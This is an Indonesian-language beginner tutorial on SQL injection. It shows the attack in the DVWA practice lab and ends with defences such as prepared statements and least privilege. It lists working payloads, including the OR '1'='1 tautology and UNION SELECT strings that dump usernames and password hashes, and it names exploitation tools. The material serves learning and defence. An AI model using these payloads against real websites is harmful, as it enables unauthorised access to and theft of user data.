# 💉 SQL Injection

## Apa itu?
Menyelundupkan perintah SQL palsu ke input website untuk mengambil/mengubah data di database.

## Analogi
Kamu bilang ke pelayan warteg: *"Nasi goreng satu, oh iya kasih semua makanan di dapur!"* — kamu nyelundupin perintah tambahan!

## Cara Kerja

Query asli:
```sql
SELECT * FROM users WHERE user_id = '1'
```

Input jahat: `1' OR '1'='1`
```sql
SELECT * FROM users WHERE user_id = '1' OR '1'='1'
-- '1'='1' selalu TRUE → semua data keluar!
```

## Praktek di DVWA

### Step 1: Login
Buka `http://localhost:8080` → Login `admin` / `password`

### Step 2: Normal Query
- Input User ID: `1`
- Hasil: 1 user (admin)

### Step 3: Injection
- Input: `1' OR '1'='1`
- Hasil: **SEMUA user kebongkar!** (admin, Gordon, Hack, Pablo, Bob)

### Step 4: Ambil Password
- Input: `' UNION SELECT user, password FROM users#`
- Hasil: Username + password hash MD5 semua user!

## Payload Penting

| Payload | Fungsi |
|---------|--------|
| `' OR '1'='1` | Lihat semua data |
| `' UNION SELECT 1,2,3#` | Cek jumlah kolom |
| `' UNION SELECT 1,version(),3#` | Versi database |
| `' UNION SELECT 1,database(),3#` | Nama database |
| `' UNION SELECT user,password FROM users#` | Bongkar password |

## Tools
- **SQLMap** — otomatis detect & exploit SQLi
- **Burp Suite** — intercept & modify request
- **sqlninja** — SQLi + reverse shell

## Pertahanan
- ✅ **Prepared Statements** (PDO/Mysqli)
- ✅ Input Validation — whitelist, bukan blacklist
- ✅ WAF (Web Application Firewall)
- ✅ Jangan tampilkan error detail ke user
- ✅ Minimal database user privileges
